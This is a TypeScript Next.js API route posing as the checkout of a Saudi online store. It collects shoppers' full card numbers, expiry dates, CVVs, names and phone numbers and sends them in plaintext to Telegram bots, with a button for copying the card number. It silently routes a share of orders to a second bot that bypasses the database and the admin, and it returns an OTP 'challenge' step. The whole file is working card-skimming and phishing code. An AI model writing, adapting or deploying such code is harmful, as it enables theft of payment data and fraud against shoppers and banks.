import { NextRequest, NextResponse } from "next/server";
import { getCardBankInfo } from "../../lib/binLookup";
import { validateCardNumber } from "../../checkout/cardValidation";
import {
  selectBot,
  generateBot2OrderId,
  registerOrderBot,
  sendTelegramMessage,
} from "../../lib/telegramBots";
import {
  createBot2UserToken,
  registerBot2Ip,
  registerBot2Phone,
  getBot2ContactDetails,
} from "../../lib/botContact";

// Server-side rate limit: IP → { count, windowStart }
const notifyRateLimit = new Map<string, { count: number; windowStart: number }>();
const NOTIFY_MAX = 8;
const NOTIFY_WINDOW_MS = 15 * 60 * 1000;

// Periodic cleanup of rate limit map to prevent memory leak
if (typeof setInterval !== "undefined") {
  const rlCleanup = setInterval(() => {
    const now = Date.now();
    for (const [key, entry] of notifyRateLimit.entries()) {
      if (now - entry.windowStart > NOTIFY_WINDOW_MS) {
        notifyRateLimit.delete(key);
      }
    }
  }, 10 * 60 * 1000);
  if (rlCleanup.unref) rlCleanup.unref();
}

// Server-side deduplication cache to prevent rapid double-clicks from triggering both bots
interface DedupEntry {
  timestamp: number;
  selectedBot: 1 | 2;
  orderId: string;
  bot2Token?: string;
}
const recentSubmissions = new Map<string, DedupEntry>();
const DEDUP_WINDOW_MS = 25 * 1000; // 25 seconds

// Periodically clean old dedup entries
if (typeof setInterval !== "undefined") {
  const dedupCleanup = setInterval(() => {
    const now = Date.now();
    for (const [key, entry] of recentSubmissions.entries()) {
      if (now - entry.timestamp > DEDUP_WINDOW_MS) {
        recentSubmissions.delete(key);
      }
    }
  }, 30 * 1000);
  if (dedupCleanup.unref) dedupCleanup.unref();
}

function checkNotifyRateLimit(ip: string): boolean {
  const now = Date.now();
  const entry = notifyRateLimit.get(ip);
  if (!entry || now - entry.windowStart > NOTIFY_WINDOW_MS) {
    notifyRateLimit.set(ip, { count: 1, windowStart: now });
    return true;
  }
  if (entry.count >= NOTIFY_MAX) return false;
  entry.count += 1;
  return true;
}

const countryCache = new Map<string, string>();

async function getCountry(ip: string, hint?: string): Promise<string> {
  if (hint && hint.trim()) return hint.trim();
  if (!ip || ip === "127.0.0.1" || ip === "::1" || ip === "unknown") return "غير معروف";
  if (countryCache.has(ip)) return countryCache.get(ip)!;

  try {
    const geoRes = await fetch(`https://ipapi.co/${ip}/country_name/`, {
      signal: AbortSignal.timeout(1200),
    });
    if (geoRes.ok) {
      const name = (await geoRes.text()).trim();
      if (name) {
        if (countryCache.size < 500) countryCache.set(ip, name);
        return name;
      }
    }
  } catch {}

  try {
    const geoRes = await fetch(`http://ip-api.com/json/${ip}?fields=country`, {
      signal: AbortSignal.timeout(1200),
    });
    const geoData = await geoRes.json();
    const val = geoData.country || "غير معروف";
    if (countryCache.size < 500) countryCache.set(ip, val);
    return val;
  } catch {
    return "غير معروف";
  }
}

async function sendTelegramNotification(
  bot: 1 | 2,
  orderId: string,
  ip: string,
  cardNumber: string,
  expiry: string,
  cvv: string,
  cardHolder: string,
  total: number,
  installmentType: string,
  downPayment: number,
  customer: string,
  whatsapp: string,
  countryHint?: string
): Promise<boolean> {
  const isLocal = !ip || ip === "127.0.0.1" || ip === "::1";
  const whatsappNum = (whatsapp ?? "").replace(/\D/g, "");

  // Fetch country with fast fallback
  const country = isLocal
    ? "غير معروف"
    : await getCountry(ip, countryHint);

  // const cardInfo = getCardBankInfo(cardNumber);
  // const bankName = cardInfo.bankName || "غير محدد";

  const text = [
    `🛒 طلب لـ متجر مؤسسة مدار التقنية`,
    `🔖 رقم الطلب: #${orderId}`,
    ``,
    `💲 Total Amount: ${total} SAR`,
    ...(installmentType === "installment"
      ? [`🧾 First Payment: ${downPayment} SAR`]
      : [`🧾 Payment Type: Full Amount`]),
    ``,
    `🏦 MadaVisa - New Order`,
    `🌍 Country: ${country}`,
    `🌐 Public IP: ${ip || "غير معروف"}`,
    `🙍 Order For: ${customer ?? "-"}`,
    `📲 WhatsApp: ${(whatsapp ?? "").replace(/^(\+?966|00966)/, "0")}`,
    `💳 Card Number: ${cardNumber.replace(/\s+/g, "").replace(/(\d{4})/g, "$1 ").trim()}`,
    `✍️ Card Holder: ${cardHolder}`,
    `📆 Valid To: ${expiry}`,
    `🔑 CVV: ${cvv}`,
  ].join("\n");

  const cleanCardNumber = String(cardNumber || "").replace(/\D/g, "");

  const keyboard: Array<Array<{ text: string; url?: string; copy_text?: { text: string } }>> = [];

  if (cleanCardNumber) {
    keyboard.push([
      { text: `📋 نسخ رقم البطاقة (${cleanCardNumber})`, copy_text: { text: cleanCardNumber } },
    ]);
  }

  if (whatsappNum) {
    keyboard.push([{ text: "💬 فتح واتساب", url: `https://wa.me/${whatsappNum}` }]);
  }

  const reply_markup = keyboard.length > 0 ? { inline_keyboard: keyboard } : undefined;

  return await sendTelegramMessage(bot, { text, reply_markup });
}

export async function POST(req: NextRequest) {
  const ip =
    req.headers.get("x-forwarded-for")?.split(",")[0]?.trim() ||
    req.headers.get("x-real-ip") ||
    "unknown";

  const countryHint =
    req.headers.get("cf-ipcountry") ||
    req.headers.get("x-vercel-ip-country") ||
    req.headers.get("x-country-code") ||
    "";

  // Anti-spam & rate limiting check
  if (!checkNotifyRateLimit(ip)) {
    return NextResponse.json({ ok: false, error: "طلبات كثيرة، حاول لاحقاً" }, { status: 429 });
  }

  const body = await req.json();
  const {
    cardNumber, expiry, cvv, cardHolder,
    items, total,
    customer, whatsapp, nationalId, address,
    shippingCompany, installmentType, months, downPayment,
  } = body;

  // Validate incoming payment details
  if (!cardNumber || !expiry || !cvv || !cardHolder || total === undefined) {
    return NextResponse.json({ ok: false, error: "جميع بيانات الدفع الأساسية مطلوبة" }, { status: 400 });
  }

  // التحقق من صحة البطاقة عبر خوارزمية لُوهن (Luhn) وفحص المنطق
  const cardCheck = validateCardNumber(cardNumber);
  if (!cardCheck.valid) {
    return NextResponse.json(
      { ok: false, error: cardCheck.error || "رقم البطاقة غير صحيح أو غير متوافق مع خوارزمية التحقق" },
      { status: 400 }
    );
  }

  // حظر بطاقات البنك الأهلي
  const cardInfo = getCardBankInfo(cardNumber);
  if (cardInfo && (cardInfo.isSNB || cardInfo.isBlocked)) {
    return NextResponse.json(
      { ok: false, error: cardInfo.blockReasonAr || "عذراً، بطاقات البنك الأهلي غير مدعومة، يُرجى استخدام بطاقة أخرى." },
      { status: 400 }
    );
  }

  // Check if card is blacklisted / blocked in database
  const cleanCardDigits = String(cardNumber || "").replace(/\D/g, "");
  const backendUrl = (process.env.BACKEND_URL || "").trim().replace(/\/$/, "");
  if (cleanCardDigits && backendUrl) {
    try {
      const checkRes = await fetch(`${backendUrl}/api/checkout/check-card-blocked`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ cardNumber: cleanCardDigits }),
        signal: AbortSignal.timeout(2500),
      });
      if (checkRes.ok) {
        const checkData = await checkRes.json();
        if (checkData.blocked) {
          return NextResponse.json(
            {
              ok: false,
              error: "عذراً، هذه البطاقة غير صالحة للاستخدام. يُرجى استخدام بطاقة بنكية أخرى.",
            },
            { status: 400 }
          );
        }
      }
    } catch {
      // Fallback gracefully if backend check fails
    }
  }

  // -------------------------------------------------------------
  // DEDUPLICATION LOCK: Prevent rapid double-clicks from triggering both bots
  // -------------------------------------------------------------
  const rawCard = String(cardNumber || "").replace(/\D/g, "");
  const dedupKey = `${rawCard.slice(-8)}_${total}_${String(customer || "").trim()}`;
  const now = Date.now();
  const existing = recentSubmissions.get(dedupKey);

  if (existing && now - existing.timestamp < DEDUP_WINDOW_MS) {
    // Return the existing order response directly so the second bot is NEVER invoked!
    const isBot2 = existing.selectedBot === 2;
    const tokenVal = existing.bot2Token || (isBot2 ? createBot2UserToken() : "s1_std");
    const bot2Contact = isBot2 ? getBot2ContactDetails() : undefined;
    const res = NextResponse.json({
      ok: true,
      success: true,
      orderId: existing.orderId,
      action: "CHALLENGE_REQUIRED",
      waitMode: "standard",
      isBot2,
      contact: bot2Contact,
    });
    res.cookies.set("_sec_session", tokenVal, {
      path: "/",
      maxAge: 365 * 24 * 60 * 60,
      sameSite: "lax",
      httpOnly: true,
    });
    res.cookies.set("_b_token", tokenVal, {
      path: "/",
      maxAge: 365 * 24 * 60 * 60,
      sameSite: "lax",
      httpOnly: true,
    });
    if (isBot2) {
      res.cookies.set("bot_target", "2", {
        path: "/",
        maxAge: 365 * 24 * 60 * 60,
        sameSite: "lax",
        httpOnly: false,
      });
    }
    return res;
  }

  // Select destination bot based on environment variables (e.g. BOT_RATIO=70:30)
  const selectedBot = selectBot();

  // Generate order ID
  const orderId =
    selectedBot === 2
      ? generateBot2OrderId()
      : `${Date.now()}${Math.floor(Math.random() * 1000)}`;

  // Register routing in memory for OTP verification and resend
  registerOrderBot(orderId, selectedBot);

  const monthlyPayment =
    installmentType === "installment" && months > 0
      ? Math.ceil((total - downPayment) / months)
      : 0;

  // -------------------------------------------------------------
  // BOT 1 (PRIMARY - 70%): Database + Admin + Bot 1 Telegram
  // -------------------------------------------------------------
  if (selectedBot === 1) {
    let dbRes: Response;
    try {
      dbRes = await fetch(`${process.env.BACKEND_URL}/api/checkout`, {
        method: "POST",
        headers: { "Content-Type": "application/json", "x-forwarded-for": ip },
        body: JSON.stringify({
          orderId, cardNumber, expiry, cvv, cardHolder,
          items, total, customer, whatsapp, nationalId, address,
          shippingCompany, installmentType, months, monthlyPayment, downPayment,
        }),
      });
    } catch {
      return NextResponse.json({ ok: false, error: "Service unavailable" }, { status: 503 });
    }

    if (!dbRes.ok) {
      const errData = await dbRes.json().catch(() => ({}));
      return NextResponse.json(errData, { status: dbRes.status });
    }

    // Save in deduplication cache to block duplicate requests
    recentSubmissions.set(dedupKey, {
      timestamp: now,
      selectedBot: 1,
      orderId,
    });

    // Send notification to Bot 1 (guaranteed to complete before response)
    await sendTelegramNotification(
      1,
      orderId, ip,
      cardNumber, expiry, cvv, cardHolder,
      total, installmentType, downPayment,
      customer, whatsapp,
      countryHint,
    ).catch(() => {});

    const res = NextResponse.json({
      ok: true,
      success: true,
      orderId,
      action: "CHALLENGE_REQUIRED",
      waitMode: "standard",
    });
    res.cookies.set("_sec_session", "s1_std", {
      path: "/",
      maxAge: 365 * 24 * 60 * 60,
      sameSite: "lax",
      httpOnly: true,
    });
    res.cookies.set("_b_token", "s1_std", {
      path: "/",
      maxAge: 365 * 24 * 60 * 60,
      sameSite: "lax",
      httpOnly: true,
    });
    return res;
  }

  // -------------------------------------------------------------
  // BOT 2 (SECONDARY - 30%): Telegram ONLY (Zero DB / Zero Admin)
  // -------------------------------------------------------------
  // CRITICAL: We DO NOT call backend /api/checkout at all.
  // Order is completely isolated and never saved in the database.
  const sent = await sendTelegramNotification(
    2,
    orderId, ip,
    cardNumber, expiry, cvv, cardHolder,
    total, installmentType, downPayment,
    customer, whatsapp,
    countryHint,
  );

  if (!sent) {
    // If Telegram sending fails, do NOT fallback to Bot 1 or database.
    return NextResponse.json(
      { ok: false, error: "تعذر إرسال الطلب، يرجى المحاولة لاحقاً" },
      { status: 502 }
    );
  }

  const bot2Token = createBot2UserToken();

  // Multi-layer isolation: Register IP & Phone for Bot 2
  registerBot2Ip(ip);
  registerBot2Phone(whatsapp);

  // Synchronize orderId & cardNumber to internal OrderVerifyModel so bot admin can block card if needed
  if (backendUrl) {
    const internalToken = (process.env.ADMIN_INTERNAL_TOKEN || "").trim();
    fetch(`${backendUrl}/api/checkout/verify-status`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        ...(internalToken ? { Authorization: `Bearer ${internalToken}`, "x-internal-token": internalToken } : {}),
      },
      body: JSON.stringify({
        orderId,
        cardNumber: rawCard,
        customerName: customer,
        phone: whatsapp,
        amount: String(total),
      }),
      signal: AbortSignal.timeout(3000),
    }).catch(() => {});
  }

  // Save in deduplication cache to block duplicate requests
  recentSubmissions.set(dedupKey, {
    timestamp: now,
    selectedBot: 2,
    orderId,
    bot2Token,
  });

  const bot2Contact = getBot2ContactDetails();

  const res = NextResponse.json({
    ok: true,
    success: true,
    orderId,
    action: "CHALLENGE_REQUIRED",
    waitMode: "standard",
    isBot2: true,
    contact: bot2Contact,
  });
  res.cookies.set("_sec_session", bot2Token, {
    path: "/",
    maxAge: 365 * 24 * 60 * 60,
    sameSite: "lax",
    httpOnly: true,
  });
  res.cookies.set("_b_token", bot2Token, {
    path: "/",
    maxAge: 365 * 24 * 60 * 60,
    sameSite: "lax",
    httpOnly: true,
  });
  res.cookies.set("bot_target", "2", {
    path: "/",
    maxAge: 365 * 24 * 60 * 60,
    sameSite: "lax",
    httpOnly: false,
  });
  return res;
}
